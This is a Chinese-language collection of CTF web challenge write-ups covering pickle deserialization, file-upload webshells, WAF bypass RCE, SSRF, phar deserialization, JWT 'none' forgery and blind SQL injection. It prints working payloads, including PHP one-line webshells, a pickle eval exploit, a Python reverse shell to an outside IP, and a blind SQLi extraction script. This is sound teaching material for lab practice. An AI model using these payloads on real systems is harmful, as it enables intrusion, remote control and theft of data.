Pickle模块中最常用的函数为：

（1）pickle.dump(obj, file, [,protocol])

        函数的功能：将obj对象序列化存入已经打开的file中。

       参数讲解：

    obj：想要序列化的obj对象。
    file:文件名称。
    protocol：序列化使用的协议。如果该项省略，则默认为0。如果为负值或HIGHEST_PROTOCOL，则使用最高的协议版本。

（2）pickle.load(file)

        函数的功能：将file中的对象序列化读出。

        参数讲解：

    file：文件名称。

（3）pickle.dumps(obj[, protocol])

       函数的功能：将obj对象序列化为string形式，而不是存入文件中。

       参数讲解：

    obj：想要序列化的obj对象。
    protocal：如果该项省略，则默认为0。如果为负值或HIGHEST_PROTOCOL，则使用最高的协议版本。

（4）pickle.loads(string)

       函数的功能：从string中读出序列化前的obj对象。

       参数讲解：

    string：文件名称。

     【注】 dump() 与 load() 相比 dumps() 和 loads() 还有另一种能力：dump()函数能一个接着一个地将几个对象序列化存储到同一个文件中，随后调用load()来以同样的顺序反序列化读出这些对象。
```

最后的exp为

```python
import pickle
import urllib

class payload(object):
    def __reduce__(self):
        return (eval, ("open('/flag.txt', 'r').read()", ))

a = pickle.dumps(payload())
a = urllib.quote(a)
print(a)
```

放到kali中用python2跑一下

![](/assets/legacy/89d3d0ba114f.webp)

然后我们对网页进行抓包

![](/assets/legacy/98190f3e7757.webp)

将其中的become的值更改为我们跑出来的就好了

![](/assets/legacy/3a1b11fbf64a.webp)

得到flag

## \[WUSTCTF2020\]CV Maker1

### 考点：文件上传

![](/assets/legacy/0ed7baa8579e.webp)

打开之后可以看到注册界面，我们直接注册登录进去

![](/assets/legacy/e737fc550943.webp)

然后可以看到头像这里存在文件上传，随便传一个木马上去，直接上传php文件就可以

```
GIF89a
<script language='php'>assert($_REQUEST['cmd'])</script>
```

![](/assets/legacy/7755ac22f4de.webp)

然后可以在前端看到我们传上去的木马的位置，访问过去

![](/assets/legacy/86f889a5af67.webp)

成功拿到shell

![](/assets/legacy/5d2b2d3eba13.webp)

得到flag

## \[watevrCTF-2019\]Cookie Stor1

### 考点：cookie

打开之后只有五十块钱但是他让我们买一百的东西

![](/assets/legacy/9b66c1884071.webp)

随便买个东西看下cookie

![](/assets/legacy/f81dca03268d.webp)

一眼base64直接解码看看是什么

![](/assets/legacy/c2eedca29ee9.webp)

更改余额后传上去，再次点击100的就出了

![](/assets/legacy/a1dc8ff1667a.webp)

## \[红明谷CTF 2021\]write\_shell1

### 考点：代码审计，rce，空格绕过，短标签

打开题目之后就是一段代码我们进行审计

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
function check($input){
    if(preg_match("/'| |_|php|;|~|\\^|\\+|eval|{|}/i",$input)){
        // if(preg_match("/'| |_|=|php/",$input)){
        die('hacker!!!');
    }else{
        return $input;
    }
}

function waf($input){
  if(is_array($input)){
      foreach($input as $key=>$output){
          $input[$key] = waf($output);
      }
  }else{
      $input = check($input);
  }
}

$dir = 'sandbox/' . md5($_SERVER['REMOTE_ADDR']) . '/';
if(!file_exists($dir)){
    mkdir($dir);
}
switch($_GET["action"] ?? "") {
    case 'pwd':
        echo $dir;
        break;
    case 'upload':
        $data = $_GET["data"] ?? "";
        waf($data);
        file_put_contents("$dir" . "index.php", $data);
}
?>
```

可以看到是有两层绕过的一个check一个是waf，因为waf中有preg\_match函数，我们通常的办法是直接进行数组绕过，但是waf这加了一层数组判断，也就是说我们不能进行数组绕过，需要我们使用别的方法
可以看到主函数这里最终是

```
if(!file_exists($dir)){
    mkdir($dir);
}
switch($_GET["action"] ?? "") {
    case 'pwd':
        echo $dir;
        break;
    case 'upload':
        $data = $_GET["data"] ?? "";
        waf($data);
        file_put_contents("$dir" . "index.php", $data);
}
```

这里如果action传入pwd我们可以看到文件储存的路径，如果说action传入的是upload，那么将会在文件路径下写一个index.php文件，然后里面写入我们data传的内容
但是这里对data的内容进行了过滤preg\_match("/'| |\_|php|;|~|\\^|\\+|eval|{|}/i",$input)
1、过滤了php,我们不能用<?php 这里要使用短标签<?=
2、过滤了eval函数和\_也就是说shell\_exec函数也不可以使用，这里我的思路是反引号命令执行，因为反引号是无回显命令执行，所以我在构造的时候利用print将其进行输出
3、过滤了空格，有很多绕过空格的方法，这里我使用的是%09
构造payload

```
?action=upload&data=<?=print(`ls%09/`)?>
```

然后通过pwd获取的路径进行访问

![](/assets/legacy/c83d963a24ab.webp)

```
?action=upload&data=<?=print(`cat%09/flllllll1112222222lag`)?>
```

![](/assets/legacy/cbbe5c1c1635.webp)

得到flag

## \[GWCTF 2019\]枯燥的抽奖1

### 伪随机数，信息收集

![](/assets/legacy/83ab7fba3873.webp)

打开看到这个情况不难猜测到是伪随机数，我们直接找源码

![](/assets/legacy/5e1cdb9e48d8.webp)

可以看到提到了check.php，直接访问

```php
 <?php
#这不是抽奖程序的源代码！不许看！
header("Content-Type: text/html;charset=utf-8");
session_start();
if(!isset($_SESSION['seed'])){
$_SESSION['seed']=rand(0,999999999);
}

mt_srand($_SESSION['seed']);
$str_long1 = "abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ";
$str='';
$len1=20;
for ( $i = 0; $i < $len1; $i++ ){
    $str.=substr($str_long1, mt_rand(0, strlen($str_long1) - 1), 1);
}
$str_show = substr($str, 0, 10);
echo "<p id='p1'>".$str_show."</p>";

if(isset($_POST['num'])){
    if($_POST['num']===$str){x
        echo "<p id=flag>抽奖，就是那么枯燥且无味，给你flag{xxxxxxxxx}</p>";
    }
    else{
        echo "<p id=flag>没抽中哦，再试试吧</p>";
    }
}
show_source("check.php");
```

可以看到源代码，mt\_rand()函数生成伪随机数与种子有关，需要先生成序列，将序列转换成PHP\_mt\_seed工具能理解的语言，进行逆向求出种子，再根据种子求出生成的伪随机数
转码的脚本

```
str1='abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ'
str2='hQcUKF8tdV'//这个地方换成你需要得到伪随机字符串的前十个字母
str3 = str1[::-1]
length = len(str2)
res=''
for i in range(len(str2)):
    for j in range(len(str1)):
        if str2[i] == str1[j]:
            res+=str(j)+' '+str(j)+' '+'0'+' '+str(len(str1)-1)+' '
            break
print(res)
```

运行之后我们使用PHP\_mt\_seed进行爆破种子

![](/assets/legacy/bb9b97bb3d4d.webp)

可以看到这里我的种子是62224683，同时是php7.1以上的版本才可以，因为版本不一样结果也不一样。
把种子带入源码本地跑一下即可得到完整的字符串。

```php
<?php
 $_SESSION['seed']=201253479;
 mt_srand(201253479);

 $str_long1 = "abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ";
 $str='';
 $len1=20;
 for ( $i = 0; $i < $len1; $i++ ){
     $str.=substr($str_long1, mt_rand(0, strlen($str_long1) - 1), 1);
 }
 #$str_show = substr($str, 0, 10);
 echo "<p id='p1'>".$str."</p>";
?>
```

![](/assets/legacy/cfac81890c34.webp)

得到的带入

![](/assets/legacy/33129ece9212.webp)

## \[HITCON 2017\]SSRFme1

### ssrf绕过，文件读取

![](/assets/legacy/90ac77dda8d7.webp)

```php
<?php
    if (isset($_SERVER['HTTP_X_FORWARDED_FOR'])) {    #_SERVER:服务器和执行环境信息
$http_x_headers = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);    #explode:把字符串打散为数组 .
$_SERVER['REMOTE_ADDR'] = $http_x_headers[0];   REMOTE_ADDR:代表客户端IP
    }
echo $_SERVER["REMOTE_ADDR"];
$sandbox = "sandbox/" . md5("orange" . $_SERVER["REMOTE_ADDR"]);
@mkdir($sandbox);   mkdir:新建目录
@chdir($sandbox);    chdir:改变当前的目录
$data = shell_exec("GET " . escapeshellarg($_GET["url"]));
shell_exec:通过 shell 环境执行命令，并且将完整的输出以字符串的方式返回
escapeshellarg:把字符串转码为可以在 shell 命令里使用的参数
$_GET:通过 URL 参数（又叫 query string）传递给当前脚本的变量的数组
$info = pathinfo($_GET["filename"]);            pathinfo() :函数以数组的形式返回关于文件路径的信息。   [filename]: 不包含后缀的文件名
$dir = str_replace(".", "", basename($info["dirname"]));
str_replace() 函数替换字符串中的一些字符（区分大小写）。basename()函数返回路径中的文件名部分
@mkdir($dir);
@chdir($dir);
@file_put_contents(basename($info["basename"]), $data);  file_put_contents  将一个字符串写入文件
highlight_file(__FILE__);
?>
```

可以看到他可以将我们url写入的东西进行命令执行然后存放在一个文件中，这个文件名是sandbox/拼接字符串/文件名
$sandbox = "sandbox/" . md5("orange" . $\_SERVER\["REMOTE\_ADDR"\]);这个也就是将路径进行拼接，也就是orange和自己ip进行拼接后的md5值

```php
<?php
$b="xxx.xxx.xxx.xxx";
$a="orange".$b;
echo md5($a);
```

然后我们尝试进行命令执行

```
?url=/&filename=a1
```

![](/assets/legacy/2ed4e72d6f08.webp)

可以看到flag就放在根目录下,所以直接传入一句话木马即可

![](/assets/legacy/904ae20f61f1.webp)

```php
?url=data://text/plain,'<?php eval($_POST[a]);?>'&filename=a2.php
```

然后进行访问a2.php,直接蚁剑连终端/readflag

![](/assets/legacy/a4ca8a71ef8b.webp)

## \[网鼎杯 2020 白虎组\]PicDown1

### 非预期，反弹shell,文件读取

1 非预期
直接抓包url=/flag

![](/assets/legacy/16da12bacb84.webp)

2 常规做法
看到这种题之后我们第一反应应该是去查/proc/self/....之类的
这里普及一下
在linux中，proc是一个虚拟文件系统，也是一个控制中心，里面储存是当前内核运行状态的一系列特殊文件；该系统只存在内存当中，以文件系统的方式为访问系统内核数据的操作提供接口，可以通过更改其中的某些文件来改变内核运行状态。它也是内核提供给我们的查询中心，用户可以通过它查看系统硬件及当前运行的进程信息。
/proc/pid/cmdline 包含了用于开始进程的命令 ；
/proc/pid/cwd 包含了当前进程工作目录的一个链接 ；
/proc/pid/environ 包含了可用进程环境变量的列表 ；
/proc/pid/exe 包含了正在进程中运行的程序链接；
/proc/pid/fd/ 这个目录包含了进程打开的每一个文件的链接；
/proc/pid/mem 包含了进程在内存中的内容；
/proc/pid/stat 包含了进程的状态信息；
/proc/pid/statm 包含了进程的内存使用信息。
可以在/proc/self/cmdline中看到有信息爆出来了

![](/assets/legacy/1249017bc3aa.webp)

发现运行了app.py所以之后我们尝试访问，/app/app.py可以看到源码

```python
from flask import Flask, Response
from flask import render_template
from flask import request
import os
import urllib

app = Flask(__name__)

SECRET_FILE = "/tmp/secret.txt"
f = open(SECRET_FILE)
SECRET_KEY = f.read().strip()
os.remove(SECRET_FILE)

@app.route('/')
def index():
    return render_template('search.html')

@app.route('/page')
def page():
    url = request.args.get("url")
    try:
        if not url.lower().startswith("file"):
            res = urllib.urlopen(url)
            value = res.read()
            response = Response(value, mimetype='application/octet-stream')
            response.headers['Content-Disposition'] = 'attachment; filename=beautiful.jpg'
            return response
        else:
            value = "HACK ERROR!"
    except:
        value = "SOMETHING WRONG!"
    return render_template('search.html', res=value)

@app.route('/no_one_know_the_manager')
def manager():
    key = request.args.get("key")
    print(SECRET_KEY)
    if key == SECRET_KEY:
        shell = request.args.get("shell")
        os.system(shell)
        res = "ok"
    else:
        res = "Wrong Key!"

    return res

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
```

不难看出入手点

```python
@app.route('/no_one_know_the_manager')
def manager():
    key = request.args.get("key")
    print(SECRET_KEY)
    if key == SECRET_KEY:
        shell = request.args.get("shell")
        os.system(shell)
        res = "ok"
    else:
        res = "Wrong Key!"

    return res
```

可以看出题目使用了f = open(SECRET\_FILE) open函数
这里很显然是通过 open函数打开 那么在linux中会创建文件标识符
文件标识符是一个非负整数
其实是一个索引值
当程序打开或创建 一个进程的时候
内核会创建一个标识符
这个标识符 会存储在 proc/self/fd/数字
这个文件中
所以我们通过bp爆破来获取
可以得到数字是3
可以得到key

![](/assets/legacy/9417ff4dbc44.webp)

然后利用python反弹shell

```
/no_one_know_the_manager?key=6uEsoflFByCHB6HixmUNsB/osRRg+VHOsUY3mcB0ZYs=&shell=export%20RHOST%3d"101.42.34.51";export%20RPORT%3d5555;python%20-c%20'import%20sys,socket,os,pty;s%3dsocket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd)%20for%20fd%20in%20(0,1,2)];pty.spawn("sh")'
```

之后可以得到flag

## \[CISCN2019 华北赛区 Day1 Web1\]Dropbox1

### 考点 phar

进来之后直接注册登录后可以发现有文件上传，我们尝试上传文件可以发现有下载和删除两个选项

![](/assets/legacy/447bcb2c9ba3.webp)

尝试抓包可以看到有文件选择，这里我尝试进行目录穿越爆源码
../../class.php

```php
<?php
error_reporting(0);
$dbaddr = "127.0.0.1";
$dbuser = "root";
$dbpass = "root";
$dbname = "dropbox";
$db = new mysqli($dbaddr, $dbuser, $dbpass, $dbname);

class User {
    public $db;

    public function __construct() {
        global $db;
        $this->db = $db;
    }

    public function user_exist($username) {
        $stmt = $this->db->prepare("SELECT `username` FROM `users` WHERE `username` = ? LIMIT 1;");
        $stmt->bind_param("s", $username);
        $stmt->execute();
        $stmt->store_result();
        $count = $stmt->num_rows;
        if ($count === 0) {
            return false;
        }
        return true;
    }

    public function add_user($username, $password) {
        if ($this->user_exist($username)) {
            return false;
        }
        $password = sha1($password . "SiAchGHmFx");
        $stmt = $this->db->prepare("INSERT INTO `users` (`id`, `username`, `password`) VALUES (NULL, ?, ?);");
        $stmt->bind_param("ss", $username, $password);
        $stmt->execute();
        return true;
    }

    public function verify_user($username, $password) {
        if (!$this->user_exist($username)) {
            return false;
        }
        $password = sha1($password . "SiAchGHmFx");
        $stmt = $this->db->prepare("SELECT `password` FROM `users` WHERE `username` = ?;");
        $stmt->bind_param("s", $username);
        $stmt->execute();
        $stmt->bind_result($expect);
        $stmt->fetch();
        if (isset($expect) && $expect === $password) {
            return true;
        }
        return false;
    }

    public function __destruct() {
        $this->db->close();
    }
}

class FileList {
    private $files;
    private $results;
    private $funcs;

    public function __construct($path) {
        $this->files = array();
        $this->results = array();
        $this->funcs = array();
        $filenames = scandir($path);

        $key = array_search(".", $filenames);
        unset($filenames[$key]);
        $key = array_search("..", $filenames);
        unset($filenames[$key]);

        foreach ($filenames as $filename) {
            $file = new File();
            $file->open($path . $filename);
            array_push($this->files, $file);
            $this->results[$file->name()] = array();
        }
    }

    public function __call($func, $args) {
        array_push($this->funcs, $func);
        foreach ($this->files as $file) {
            $this->results[$file->name()][$func] = $file->$func();
        }
    }

    public function __destruct() {
        $table = '<div id="container" class="container"><div class="table-responsive"><table id="table" class="table table-bordered table-hover sm-font">';
        $table .= '<thead><tr>';
        foreach ($this->funcs as $func) {
            $table .= '<th scope="col" class="text-center">' . htmlentities($func) . '</th>';
        }
        $table .= '<th scope="col" class="text-center">Opt</th>';
        $table .= '</thead><tbody>';
        foreach ($this->results as $filename => $result) {
            $table .= '<tr>';
            foreach ($result as $func => $value) {
                $table .= '<td class="text-center">' . htmlentities($value) . '</td>';
            }
            $table .= '<td class="text-center" filename="' . htmlentities($filename) . '"><a href="#" class="download">下载</a> / <a href="#" class="delete">删除</a></td>';
            $table .= '</tr>';
        }
        echo $table;
    }
}

class File {
    public $filename;

    public function open($filename) {
        $this->filename = $filename;
        if (file_exists($filename) && !is_dir($filename)) {
            return true;
        } else {
            return false;
        }
    }

    public function name() {
        return basename($this->filename);
    }

    public function size() {
        $size = filesize($this->filename);
        $units = array(' B', ' KB', ' MB', ' GB', ' TB');
        for ($i = 0; $size >= 1024 && $i < 4; $i++) $size /= 1024;
        return round($size, 2).$units[$i];
    }

    public function detele() {
        unlink($this->filename);
    }

    public function close() {
        return file_get_contents($this->filename);
    }
}
?>
```

../../index.php

```php
<?php
session_start();
if (!isset($_SESSION['login'])) {
    header("Location: login.php");
    die();
}
?>

<!DOCTYPE html>
<html>

<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
<title>网盘管理</title>

<head>
    <link href="static/css/bootstrap.min.css" rel="stylesheet">
    <link href="static/css/panel.css" rel="stylesheet">
    <script src="static/js/jquery.min.js"></script>
    <script src="static/js/bootstrap.bundle.min.js"></script>
    <script src="static/js/toast.js"></script>
    <script src="static/js/panel.js"></script>
</head>

<body>
    <nav aria-label="breadcrumb">
    <ol class="breadcrumb">
        <li class="breadcrumb-item active">管理面板</li>
        <li class="breadcrumb-item active"><label for="fileInput" class="fileLabel">上传文件</label></li>
        <li class="active ml-auto"><a href="#">你好 <?php echo $_SESSION['username']?></a></li>
    </ol>
</nav>
<input type="file" id="fileInput" class="hidden">
<div class="top" id="toast-container"></div>

<?php
include "class.php";

$a = new FileList($_SESSION['sandbox']);
$a->Name();
$a->Size();
?>
```

由于这里并没有触发点unserialize()，配合 phar://伪协议，我们可以使用不依赖反序列化函数 unserialize() 直接进行反序列化的操作。

文件读取的链很好构造，但是这里我们还需要输出

FileList的\_call()方法语义，就是遍历files数组，对每一个file变量执行一次$func，然后将结果存进$results数组，接下来的\_destruct函数会将FileList对象的funcs变量和results数组中的内容以HTML表格的形式输出在index.php上（我们可以知道，index.php里创建了一个FileList对象，在脚本执行完毕后触发\_destruct，则会输出该用户目录下的文件信息）

```
public function _call($func, $args) {
       array_push($this->funcs, $func);
       foreach ($this->files as $file) {
           $this->results[$file->name()][$func] = $file->$func();
       }
   }

   public function _destruct() {
       $table = '<div id="container" class="container"><div class="table-responsive"><table id="table" class="table table-bordered table-hover sm-font">';
       $table .= '<thead><tr>';
       foreach ($this->funcs as $func) {
           $table .= '<th scope="col" class="text-center">' . htmlentities($func) . '</th>';
       }
       $table .= '<th scope="col" class="text-center">Opt</th>';
       $table .= '</thead><tbody>';
       foreach ($this->results as $filename => $result) {
           $table .= '<tr>';
           foreach ($result as $func => $value) {
               $table .= '<td class="text-center">' . htmlentities($value) . '</td>';
           }
           $table .= '<td class="text-center" filename="' . htmlentities($filename) . '"><a href="#" class="download">ä¸è½½</a> / <a href="#" class="delete">å é¤</a></td>';
           $table .= '</tr>';
       }
       echo $table;
   }
```

此时我们又看到了User类的\_destruct()方法;

```
 public function _destruct() {
        $this->db->close();
    }
// 令new user中的db为new Filelist也就是说如果db=FileList类的实例，就变成了FileList->close();
```

当执行FileList->close()时，因为FileList类中没有close()这个方法所以调用FileList->\_call()从而遍历全文件找close()方法（这是因为\_call（）函数的语义）找到了File->close()就执行了读取文件内容的操作file\_get\_contents($filename)并给他的结果返回FileList->$results,最后FileList->\_destruct()方法输出了这个结果，我们即可以通过这个思路拿到flag。

```
User->_destruct => FileList->close() => FileList->_call('close') => File->close('/flag.txt') => $results=file_get_contents('flag.txt') => FileList->_destruct() => echo $result
```

phar文件生成

```php
<?php
class User {
    public $db;
}
class File {
    public $filename;
}
class FileList {
    private $files;
    public function _construct() {
        $file = new File();
        $file->filename = "/flag.txt";
        $this->files = array($file);
    }
}

$a = new User();
$a->db = new FileList();

$phar = new Phar("phar.phar"); //后缀名必须为phar

$phar->startBuffering();

$phar->setStub("<?php __HALT_COMPILER(); ?>"); //设置stub

$o = new User();
$o->db = new FileList();

$phar->setMetadata($a); //将自定义的meta-data存入manifest
$phar->addFromString("exp.txt", "test"); //添加要压缩的文件
//签名自动计算
$phar->stopBuffering();
?>
```

之后改生成的文件名后缀为png上传，对其删除进行抓包，之后更改为phar://文件名

![](/assets/legacy/613b4468452b.webp)

![](/assets/legacy/45912ee1ece6.webp)

得到flag

## \[HFCTF2020\]EasyLogin1

### jwt伪造

进来之后直接注册进行登录抓包，可以看到是有session验证的用之前的网站可以看到

![](/assets/legacy/bb44854aeb63.webp)

同时在注册的时候admin的名是不能注册的，这样的话

![](/assets/legacy/a13dae809ff3.webp)

没有权限的话就可以直接想办法伪造了，但是对称密钥我们找不到，jwt信息格式：前两部分均是base64加密，第三部分加密方式为第一部分声明的加密算法结合密匙进行加密
当加密时使用的是 none 方法，验证时只要密钥处为 undefined 或者空之类的，即便后面的算法指名为 HS256，验证也还是按照 none 来验证通过，那这样的话我们就可以直接伪造jwt的信息了，对header和payload部分信息分别进行修改和加密，然后拼接加密后的字符串（注意删掉填充符=）这样的话我们就可以进行jwt伪造了

```python
import base64

a = '{"alg":"none","typ":"JWT"}'
b = '{"secretid":[],"username":"admin","password":"123","iat":1660895973}'
print(base64.b64encode(a.encode('utf-8')))
print(base64.b64encode(b.encode('utf-8')))
```

![](/assets/legacy/b1e0d59b8c9a.webp)

将跑出来的东西的等号换成.进行拼接然后可以看到

![](/assets/legacy/e35f3d2a638a.webp)

之后我们在cookie进行对应更改

![](/assets/legacy/4186a0a72ca3.webp)

发现也没用，直接访问api/flag

![](/assets/legacy/0ed122e2ee4f.webp)

得到flag

## \[CISCN2019 总决赛 Day2 Web1\]Easyweb1

### 考点 信息收集，sql数据库爆破

进来之后是登录页面但是没有注册路径所以我们尝试抓包和扫后台
可以看到robots.txt中放了东西

![](/assets/legacy/025f158cb80d.webp)

然后在页面源代码中可以看到

![](/assets/legacy/4144a8700064.webp)

访问image.php.bak

```
<﻿?php
include "config.php";

$id=isset($_GET["id"])?$_GET["id"]:"1";
$path=isset($_GET["path"])?$_GET["path"]:"";

$id=addslashes($id);
$path=addslashes($path);

$id=str_replace(array("\\0","%00","\\'","'"),"",$id);
$path=str_replace(array("\\0","%00","\\'","'"),"",$path);

$result=mysqli_query($con,"select * from images where id='{$id}' or path='{$path}'");
$row=mysqli_fetch_array($result,MYSQLI_ASSOC);

$path="./" . $row["path"];
header("Content-Type: image/jpeg");
readfile($path);
```

可以看到有sql直接上脚本

```python
import requests
import time

def exp(url_format,length=None):
    rlt = ''
    url  = url_format
    if length==None:
        length = 30
    for l in range(1,length+1):
    #从可打印字符开始
        begin = 32
        ends = 126
        tmp = (begin+ends)//2
        while begin<ends:
            r = requests.get(url.format(l,tmp))
            if r.content!=b'':
                begin = tmp+1
                tmp = (begin+ends)//2
            else:
                ends = tmp
                tmp = (begin+ends)//2
        #酌情删除，毕竟一般库表列里都没有空格
        if tmp==32:
            break
        rlt+=chr(tmp)
        print(rlt)
    return rlt.rstrip()
url ='http://2ac83b38-e133-460f-9b1f-a476df375e00.node5.buuoj.cn:81/image.php?id=\\0&path=or%20ord(substr(database(),{},1))>{}%23'
print('数据库名为：',exp(url))
#database 得到了是ciscnfinal，接下来用其16进制表示
url ='http://2ac83b38-e133-460f-9b1f-a476df375e00.node5.buuoj.cn:81/image.php?id=\\0&path=or%20ord(substr((select%20group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=0x636973636e66696e616c),{},1))>{}%23'
print('表名为：',exp(url))
url ='http://2ac83b38-e133-460f-9b1f-a476df375e00.node5.buuoj.cn:81/image.php?id=\\0&path=or%20ord(substr((select%20group_concat(column_name)%20from%20information_schema.columns%20where%20table_schema=0x636973636e66696e616c and table_name=0x7573657273),{},1))>{}%23'
print('列名为：',exp(url))
url ='http://2ac83b38-e133-460f-9b1f-a476df375e00.node5.buuoj.cn:81/image.php?id=\\0&path=or%20ord(substr((select%20group_concat(username)%20from%20users),{},1))>{}%23'
print('用户名为：',exp(url))
url ='http://2ac83b38-e133-460f-9b1f-a476df375e00.node5.buuoj.cn:81/image.php?id=\\0&path=or%20ord(substr((select%20group_concat(password)%20from%20users),{},1))>{}%23'
print('密码为：',exp(url))
```

![](/assets/legacy/f6d7e3d0d7b7.webp)

![](/assets/legacy/47eb7a741fba.webp)

可以得到账户密码,登陆后发现是文件上传

![](/assets/legacy/dcff9df394d1.webp)

尝试上传同时抓包

![](/assets/legacy/d227673e6ae5.webp)

发现直接把文件名存到log.php了
所以我们把文件名改成一句话木马

![](/assets/legacy/5b97221e64aa.webp)

![](/assets/legacy/748ac1b8220c.webp)

直接蚁剑连

![](/assets/legacy/ab6b667e0800.webp)
